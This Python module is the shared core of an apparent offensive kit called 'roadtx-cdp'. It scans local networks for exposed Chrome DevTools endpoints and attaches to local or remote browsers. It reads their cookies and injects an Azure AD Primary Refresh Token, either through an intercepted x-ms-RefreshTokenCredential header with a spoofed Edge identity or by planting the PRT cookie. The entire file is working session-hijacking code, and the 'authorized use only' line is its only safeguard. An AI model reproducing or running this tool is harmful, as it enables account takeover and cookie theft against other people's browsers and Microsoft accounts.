#!/usr/bin/env python3
"""
cdp_common.py — shared CDP + PRT logic for the roadtx-cdp kit.

Imported by:
  * cdp_inject.py    (local:  launches Chrome, injects a PRT session into it)
  * remote_inject.py (remote: injects into an already-running Chrome on the LAN)
  * scan_cdp.py      (LAN scanner that finds CDP endpoints)

Design rules:
  * All HTTP against the CDP HTTP endpoints (/json/version, /json/list,
    /json/new) is stdlib-only (urllib) so the scanner runs on Windows and
    Linux with zero pip installs.
  * The websocket CDP client needs `websocket-client` (the same dependency the
    local injector always used). It is imported lazily so the scanner never
    requires it.
  * PRT cookie minting needs roadlib (installed with roadtx). Also imported
    lazily — only the injectors (and only when actually minting) need it.

Authorized use only — see README.md. Do not use on machines you do not control.
"""

import binascii
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

try:
    import websocket
except ImportError:
    websocket = None

try:
    from roadtools.roadlib.auth import Authentication
    HAS_ROADLIB = True
except ImportError:
    HAS_ROADLIB = False

# ---------------------------------------------------------------------------
# Constants (mirror roadtx/roadtools/roadtx/selenium.py)
# ---------------------------------------------------------------------------
EDGE_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
           "(KHTML, like Gecko) Chrome/103.0.5060.134 Safari/537.36 Edg/103.0.1264.71")
AUTH_PATH_FRAGMENTS = ("/authorize", "/login", "/kmsi", "/reprocess", "/resume")
PRT_COOKIE_NAME = "x-ms-RefreshTokenCredential"
ESTSAUTH_NAMES = ("ESTSAUTH", "ESTSAUTHPERSISTENT", "ESTSAUTHLC", "ESTSAUTHPERSISTENTLC")

# Client id used for PRT cookie minting (same as roadtx)
AAD_CLIENT_ID = "04b07795-8ddb-461a-bbee-02f9e1bf7b46"

# Ports that Chrome/Edge commonly bind for --remote-debugging-port
DEFAULT_CDP_PORTS = "9222,9223,9224,9225,9226,9227,9228,9229,9333"

# UA used by the scanner's HTTP requests (keeps odd WAFs happy)
SCANNER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36")


# ---------------------------------------------------------------------------
# Logging
# ---------------------------------------------------------------------------
class Logger:
    def __init__(self, logfile=None):
        self.logfile = logfile

    def log(self, msg):
        line = f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
        print(line, flush=True)
        if self.logfile:
            try:
                with open(self.logfile, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            except OSError:
                pass


# ---------------------------------------------------------------------------
# CDP HTTP helpers (stdlib urllib — usable by the scanner with no deps)
# ---------------------------------------------------------------------------
def _http_json(url, timeout, method="GET"):
    """GET/PUT a URL and return parsed JSON. Raises on any failure."""
    req = urllib.request.Request(url, method=method)
    req.add_header("User-Agent", SCANNER_UA)
    req.add_header("Accept", "application/json")
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read(1_048_576)  # cap: 1 MB is plenty for CDP metadata
    return json.loads(raw.decode("utf-8", "replace"))


def _hostport(host, port):
    """'host:port' with IPv6 literals bracketed, e.g. [::1]:9222."""
    if ":" in host and not host.startswith("["):
        return f"[{host}]:{port}"
    return f"{host}:{port}"


def cdp_version(host, port, timeout=1.0):
    """GET /json/version -> dict (raises if unreachable / not JSON)."""
    return _http_json(f"http://{_hostport(host, port)}/json/version", timeout)


def cdp_targets(host, port, timeout=1.0):
    """GET /json/list -> list of target dicts (raises on failure)."""
    data = _http_json(f"http://{_hostport(host, port)}/json/list", timeout)
    if isinstance(data, dict):
        # Some builds return {"targets": [...]}
        data = data.get("targets", [])
    return data


def cdp_new_target(host, port, url="about:blank", timeout=1.0):
    """PUT /json/new?<url> -> new target dict (raises on failure).

    Modern Chrome requires PUT for /json/new; the URL query param is the
    page to open."""
    q = urllib.parse.quote(url, safe="")
    return _http_json(f"http://{_hostport(host, port)}/json/new?{q}", timeout, method="PUT")


def is_cdp_version(data):
    """True if a /json/version response really comes from a CDP endpoint."""
    return (isinstance(data, dict)
            and "Browser" in data
            and "webSocketDebuggerUrl" in data
            and "Protocol-Version" in data)


def rewrite_ws_url(ws_url, host, port):
    """Rewrite the host:port inside a ws:// URL returned by Chrome.

    Chrome advertises ws://127.0.0.1:9222/... in /json/* even when reached
    remotely, so for remote injection the netloc must be swapped for the
    address we actually connected to."""
    try:
        p = urllib.parse.urlparse(ws_url)
        if p.scheme not in ("ws", "wss"):
            return ws_url
        return urllib.parse.urlunparse(
            (p.scheme, _hostport(host, port), p.path, p.params, p.query, p.fragment))
    except Exception:
        return ws_url


def pick_page_target(host, port, create=True, timeout=1.0):
    """Return (target_id, ws_url, created) of the first page target on the endpoint.

    If no page target exists and create=True, opens about:blank via
    /json/new (PUT) and returns created=True. Raises RuntimeError if nothing
    usable is found."""
    targets = cdp_targets(host, port, timeout)
    for t in targets:
        if isinstance(t, dict) and t.get("type") == "page" and t.get("webSocketDebuggerUrl"):
            return t["id"], t["webSocketDebuggerUrl"], False
    if not create:
        raise RuntimeError(f"no page target on {host}:{port} (and create=False)")
    t = cdp_new_target(host, port, "about:blank", timeout)
    if isinstance(t, list):  # very old Chrome returns a list
        t = next((x for x in t if x.get("type") == "page"), {})
    if not t.get("webSocketDebuggerUrl"):
        raise RuntimeError(f"/json/new on {host}:{port} did not return a page target")
    return t["id"], t["webSocketDebuggerUrl"], True


# ---------------------------------------------------------------------------
# PRT loading + cookie minting (via roadlib)
# ---------------------------------------------------------------------------
def load_prt(prt_file, prt_json=None):
    """Load roadtx.prt JSON from a file, an inline --prt-json string, or stdin.

    Returns (prt, session_key_bytes)."""
    if prt_json is not None:
        data = json.loads(prt_json)
    elif prt_file == "-":
        data = json.load(sys.stdin)
    else:
        with open(prt_file, "r", encoding="utf-8") as f:
            data = json.load(f)
    if "refresh_token" not in data or "session_key" not in data:
        raise ValueError("PRT data does not look like a roadtx.prt file "
                         "(missing refresh_token/session_key)")
    prt = data["refresh_token"]
    sk = data["session_key"]
    if not sk:
        raise ValueError("PRT data has an empty session_key — cannot mint PRT cookies. "
                         "Obtain the PRT with 'roadtx prt' (not PRTv4) so a session key is saved.")
    try:
        session_key = binascii.unhexlify(sk)
    except (binascii.Error, ValueError):
        raise ValueError("session_key in PRT data is not valid hex")
    return prt, session_key


def mint_prt_cookie(prt, session_key, nonce=None):
    """Mint a KDF v2 PRT cookie. Mirrors roadtx selenium behavior:
       use the sso_nonce from the URL when present, otherwise time-based (iat)."""
    if not HAS_ROADLIB:
        raise RuntimeError("roadlib not importable — is roadtx installed? "
                           "(pip install roadtx)")
    auth = Authentication(client_id=AAD_CLIENT_ID)
    return auth.create_prt_cookie_kdf_ver_2(prt, session_key, nonce)


def fetch_srv_nonce():
    """Ask login.microsoftonline.com for a server nonce (cookie-mode only)."""
    if not HAS_ROADLIB:
        return None
    try:
        auth = Authentication(client_id=AAD_CLIENT_ID)
        return auth.get_srv_challenge()["Nonce"]
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Minimal CDP client over websocket-client
# ---------------------------------------------------------------------------
class CDP:
    def __init__(self, ws_url, logger):
        if websocket is None:
            raise RuntimeError("websocket-client is not installed (pip install websocket-client)")
        self.logger = logger
        # Chrome >= 111 rejects WS connections from unknown origins unless the
        # browser was started with --remote-allow-origins=*. "http://localhost"
        # is in the default allow-list, so send it as our Origin.
        self.ws = websocket.create_connection(ws_url, timeout=10, origin="http://localhost")
        self.ws.settimeout(1.0)
        self.msg_id = 0
        self.request_handler = None  # callable(request_id, url, headers, method)

    def call(self, method, params=None, timeout=30.0):
        """Send a command, return the full response dict (may contain 'error').

        Raises TimeoutError if no response arrives within `timeout` seconds
        (some commands — e.g. Page.navigate — only answer when the navigation
        commits, which can hang on a slow/unreachable target URL)."""
        self.msg_id += 1
        mid = self.msg_id
        self.ws.send(json.dumps({"id": mid, "method": method, "params": params or {}}))
        deadline = time.time() + timeout
        while True:
            try:
                msg = json.loads(self.ws.recv())
            except websocket.WebSocketTimeoutException:
                if time.time() > deadline:
                    raise TimeoutError(
                        f"CDP command '{method}' (id {mid}) timed out after {timeout}s")
                continue
            if msg.get("id") == mid:
                return msg
            self._handle_event(msg)

    def send(self, method, params=None):
        """Fire-and-forget: send a command without waiting for its response.

        Used for Page.navigate so a slow/hanging navigation can never block
        the injection flow — the response (which only arrives on commit) is
        later consumed and ignored by the event loop."""
        self.msg_id += 1
        self.ws.send(json.dumps({"id": self.msg_id, "method": method, "params": params or {}}))
        return self.msg_id

    def _handle_event(self, msg):
        method = msg.get("method")
        if method == "Fetch.requestPaused" and self.request_handler:
            params = msg.get("params", {})
            req = params.get("request", {})
            self.request_handler(
                params.get("requestId"),
                req.get("url", ""),
                req.get("headers", {}),
                req.get("method", "GET"),
            )
        # Other events (Page.*, Network.*) are ignored

    def drain(self, seconds):
        """Process incoming events for up to `seconds` seconds."""
        deadline = time.time() + seconds
        while time.time() < deadline:
            try:
                msg = json.loads(self.ws.recv())
                self._handle_event(msg)
            except websocket.WebSocketTimeoutException:
                pass
            except websocket.WebSocketException:
                return  # connection gone — stop draining; next call() will notice
            except OSError:
                return

    def close(self):
        try:
            self.ws.close()
        except Exception:
            pass


def get_all_cookies(cdp):
    resp = cdp.call("Network.getAllCookies")
    if resp.get("error"):
        return []
    return resp.get("result", {}).get("cookies", [])


def has_estsauth(cookies):
    for c in cookies:
        if c.get("name") in ESTSAUTH_NAMES and "login.microsoftonline.com" in c.get("domain", ""):
            return True
    return False


# ---------------------------------------------------------------------------
# Request interception (mode: header)
# ---------------------------------------------------------------------------
def make_header_interceptor(cdp, prt, session_key, logger, extra_ua=True):
    """Returns a request_handler for CDP Fetch.requestPaused that injects the
       x-ms-RefreshTokenCredential header (mirrors roadtx selenium interceptor)."""

    def handler(request_id, url, headers, method):
        new_headers = []
        additions = []
        if extra_ua:
            additions.append({"name": "User-Agent", "value": EDGE_UA})
            additions.append({"name": "Sec-CH-UA",
                              "value": '" Not;A Brand";v="99", "Microsoft Edge";v="103", "Chromium";v="103"'})
            additions.append({"name": "Sec-CH-UA-Mobile", "value": "?0"})
            additions.append({"name": "Sec-CH-UA-Platform", "value": '"Windows"'})

        parsed = urllib.parse.urlparse(url)
        if parsed.netloc == "login.microsoftonline.com" and \
                any(frag in parsed.path for frag in AUTH_PATH_FRAGMENTS):
            # Mint a PRT cookie, using sso_nonce when present (roadtx behavior)
            nonce = None
            q = urllib.parse.parse_qs(parsed.query)
            if "sso_nonce" in q:
                nonce = q["sso_nonce"][0]
            try:
                cookie = mint_prt_cookie(prt, session_key, nonce)
                additions.append({"name": "x-ms-RefreshTokenCredential", "value": cookie})
                logger.log(f"  [inject] {parsed.netloc}{parsed.path} nonce={'yes' if nonce else 'no'}")
            except Exception as exc:
                logger.log(f"  [inject] WARNING: could not mint PRT cookie: {exc}")

        # Merge: keep original headers, override with our additions
        for name, value in headers.items():
            lname = name.lower()
            if any(a["name"].lower() == lname for a in additions):
                continue
            new_headers.append({"name": name, "value": value})
        new_headers.extend(additions)

        resp = cdp.call("Fetch.continueRequest",
                        {"requestId": request_id, "headers": new_headers})
        if resp.get("error"):
            # Some Chrome versions refuse certain header overrides; retry unmodified
            logger.log(f"  [inject] header override rejected ({resp['error'].get('message', '?')}), retrying plain")
            cdp.call("Fetch.continueRequest", {"requestId": request_id})

    return handler


# ---------------------------------------------------------------------------
# Cookie-planting mode (fallback)
# ---------------------------------------------------------------------------
def plant_prt_cookie(cdp, prt, session_key, logger):
    nonce = fetch_srv_nonce()
    try:
        cookie = mint_prt_cookie(prt, session_key, nonce)
    except Exception as exc:
        logger.log(f"  [cookie] could not mint PRT cookie: {exc}")
        return False
    params = {
        "name": PRT_COOKIE_NAME,
        "value": cookie,
        "url": "https://login.microsoftonline.com/",
        "secure": True,
        "httpOnly": False,
    }
    resp = cdp.call("Network.setCookie", params)
    ok = resp.get("result", {}).get("success") is True
    logger.log(f"  [cookie] planted {PRT_COOKIE_NAME} "
               f"(nonce={'yes' if nonce else 'no'}, success={ok}) "
               f"— valid ~5 minutes")
    return ok
